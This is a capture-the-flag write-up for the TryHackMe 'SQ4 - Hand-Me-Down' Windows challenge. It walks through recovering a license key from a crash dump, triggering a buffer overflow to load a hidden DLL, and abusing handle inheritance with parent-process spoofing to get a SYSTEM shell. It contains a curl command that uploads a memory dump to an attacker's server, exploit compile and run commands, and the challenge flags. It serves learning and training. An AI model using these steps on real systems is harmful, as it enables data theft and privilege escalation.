
# TryHackMe: SQ4 - Hand-Me-Down Writeup

**Difficulty:** Medium / Hard
**Category:** Windows Reverse Engineering, Memory Forensics, Privilege Escalation
**Target IP:** `10.113.158.88` (Dynamic)

## 📖 Executive Summary
The target is a Windows jumpbox (`TBL-JUMP-01`) left behind by a contractor. The local Administrator password has been changed, leaving us with a standard user account (`testuser`). We must analyze a "device-health monitoring agent" left on the system. 

We begin by extracting a memory crash dump of the service (`svchost.exe`) to recover the agent's plaintext license key. Next, we reconstruct a custom DLL from the memory dump to reverse engineer a buffer overflow vulnerability. By triggering the overflow, we force the service to load a hidden extension DLL. Finally, we exploit a Windows Handle Inheritance flaw in this extension: the SYSTEM service passes a privileged handle to a user-level tray application. We compile a custom C exploit to duplicate this handle and spawn a SYSTEM shell, retrieving the root flag.

---

## 🔍 1. Initial Access and Reconnaissance
We connect to the target via RDP using the provided credentials:
*   **Username:** `testuser`
*   **Password:** `Timberline2026!`

Once on the desktop, we open **PowerShell** and investigate the contractor's monitoring agent. The briefing mentions he "left in a hurry," and we know the agent generates crash dumps. We check the standard crash dump directory:

```powershell
whoami
$dumpDir = 'C:\ProgramData\Timberline Systems\Device Health\crashdumps'
Get-ChildItem -LiteralPath $dumpDir | Select-Object Name, Length, LastWriteTime
```
We find an initial dump: `svchost.exe.4392.dmp` (approx 26MB). 

## 🔓 2. Extracting the User Flag (License Key)
Because the agent runs inside `svchost.exe` (which is managed by the Service Control Manager), its memory is captured in the dump. We need to transfer this file to our Kali machine for analysis.

**Transferring the Dump:**
We start a Python upload server on Kali:
```bash
python3 -m pip install uploadserver
python3 -m uploadserver 8000
```
Then, we use `curl.exe` from Windows to upload the dump to Kali:
```powershell
curl.exe -F "files=@C:\ProgramData\Timberline Systems\Device Health\crashdumps\svchost.exe.4392.dmp" http://<KALI_IP>:8000/upload
```

**Extracting the Flag:**
Windows uses UTF-16LE encoding for strings. We use the `strings` utility on Kali to search the raw memory dump for environment variables:
```bash
strings -a -el svchost.exe.4392.dmp | grep 'TDHA_LICENCE_KEY='
```
**Result:** `TDHA_LICENCE_KEY=THM{cr4sh_dump5_n3v3r_f0rg3t}`
*This is our first flag.*

<img width="1326" height="457" alt="image" src="https://github.com/user-attachments/assets/6e813fb4-3b47-4d83-ad93-31c36fdb6343" />



---

## 🔬 3. Reversing the Core DLL from Memory
Since we only have the `.dmp` file, we need to extract the agent's core DLL (`TimberlineHealthCore.dll`) from the process's memory space.

We use the scripts provided in the challenge repository:
1.  **`sq4_modules.py`**: Reads the `ModuleListStream` from the minidump to find the base address and size of the loaded DLL.
2.  **`sq4_recover.py`**: Uses the base address and size to carve the raw memory bytes out of the dump.
3.  **`sq4_fix_pe.py`**: Adjusts the PE section headers so tools like `rabin2` or Ghidra can read the carved binary.

```bash
# Find the DLL's memory location
python3 sq4_modules.py svchost.exe.4392.dmp TimberlineHealthCore

# Carve and fix the DLL
read CORE_BASE CORE_SIZE _ < <(python3 sq4_modules.py svchost.exe.4392.dmp TimberlineHealthCore | tail -n 1)
python3 sq4_recover.py svchost.exe.4392.dmp "$CORE_BASE" "$CORE_SIZE" TimberlineHealthCore.memory.bin
python3 sq4_fix_pe.py TimberlineHealthCore.memory.bin TimberlineHealthCore.recovered.dll
```

<img width="1142" height="365" alt="image" src="https://github.com/user-attachments/assets/7107e356-50e7-49f1-9a2a-868ed71a5a18" />


**Analyzing the Vulnerability:**
Using `rabin2` or a disassembler, we analyze the recovered DLL. We discover a vulnerability: the service reads the `TDHA_ASSET_TAG` environment variable and copies it into a 64-character buffer **without checking the length**. If we supply a long string (e.g., 80 "A"s), it causes a buffer overflow, crashing the service and generating a new dump.

Furthermore, the code checks for the existence of `C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log`. If this file exists, it loads a hidden extension (`TimberlineHealthExt.dll`) and spawns a tray application in debug mode.

---

## 💥 4. Triggering the Overflow to Load the Extension
We need a new dump that includes the loaded extension. 

**On Windows:**
1. Create the trigger log file (we have write access to the `logs` directory):
   ```powershell
   $debugLog = 'C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log'
   New-Item -ItemType File -Path $debugLog -Force
   ```
2. Set the malicious environment variable to trigger the crash:
   ```powershell
   [Environment]::SetEnvironmentVariable('TDHA_ASSET_TAG', ('A' * 80), 'User')
   ```
3. Wait for the crash, note the new dump file (e.g., `svchost.exe.2284.dmp`), and immediately clear the variable to stop further crashes:
   ```powershell
   [Environment]::SetEnvironmentVariable('TDHA_ASSET_TAG', $null, 'User')
   ```

We upload the new dump to Kali and repeat the extraction process, this time targeting `TimberlineHealthExt.dll`:
```bash
read EXT_BASE EXT_SIZE _ < <(python3 sq4_modules.py dump-debug.dmp TimberlineHealthExt | tail -n 1)
python3 sq4_recover.py dump-debug.dmp "$EXT_BASE" "$EXT_SIZE" TimberlineHealthExt.memory.bin
python3 sq4_fix_pe.py TimberlineHealthExt.memory.bin TimberlineHealthExt.recovered.dll
```

## 🚀 5. Privilege Escalation via Handle Inheritance
We analyze `TimberlineHealthExt.recovered.dll` and find the root cause of the vulnerability: **Handle Inheritance**.

The extension's `ExtStartSession` function (running as SYSTEM) does the following:
1. Opens a handle to **its own process** (`svchost.exe`) with `PROCESS_ALL_ACCESS`.
2. Marks that handle as **inheritable** (`SetHandleInformation`).
3. Spawns the user-facing `TimberlineHealthTray.exe` as `testuser` using `CreateProcessAsUserW` with `bInheritHandles=TRUE`.

Because `testuser` owns the tray process, it inherits a powerful handle to the SYSTEM process. We can abuse this by passing the tray process as the "parent" for a new process. The new process will inherit the SYSTEM token.

**The Exploit (`sq4_parent.c`):**
The provided C code does the heavy lifting. It:
1. Enumerates the handles of the tray process.
2. Finds the inherited handle pointing to `svchost.exe`.
3. Duplicates the handle.
4. Uses `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS` to force a newly spawned PowerShell process to use `svchost.exe` as its parent, thereby inheriting its SYSTEM privileges.
5. Runs `sq4_root.ps1` to read the Administrator's flag.

**Compiling and Executing:**
We compile the exploit on Kali:
```bash
x86_64-w64-mingw32-gcc -O2 -s -o sq4_parent.exe sq4_parent.c
```

We upload `sq4_parent.exe` and `sq4_root.ps1` to the Windows box. Next, we find the PID of the tray process spawned during the crash:
```powershell
Get-Process -Name TimberlineHealthTray | Sort-Object StartTime -Descending | Select-Object Id, Path
```
*(Assuming the PID is `6404`)*, we execute the exploit:
```powershell
& "$env:USERPROFILE\Downloads\sq4_parent.exe" 6404 "$env:USERPROFILE\Downloads\sq4_root.ps1"
```

The exploit successfully spawns a SYSTEM process and drops the results in `sq4_root_result.txt` on the desktop. 

```powershell
Get-Content -LiteralPath "$env:USERPROFILE\Desktop\sq4_root_result.txt"
```
**Result:**
`IDENTITY=nt authority\system`
`FLAG=THM{4_d00r_k3pt_0p3n_f0r_y}`

<img width="828" height="323" alt="image" src="https://github.com/user-attachments/assets/5800cb0f-4e5a-4471-b88d-33e8fba26dc9" />


---

## 🏁 Flags Summary
*   **User Flag (License Key):** `THM{cr4sh_dump5_n3v3r_f0rg3t}`
*   **Root Flag:** `THM{4_d00r_k3pt_0p3n_f0r_y}`

*(Bonus: The `sq4_root.ps1` script also searches for other text files and found a hidden config flag in `agent.conf`: `THM{cr4sh_dump5_n3v3r_f0rg3t}`).*
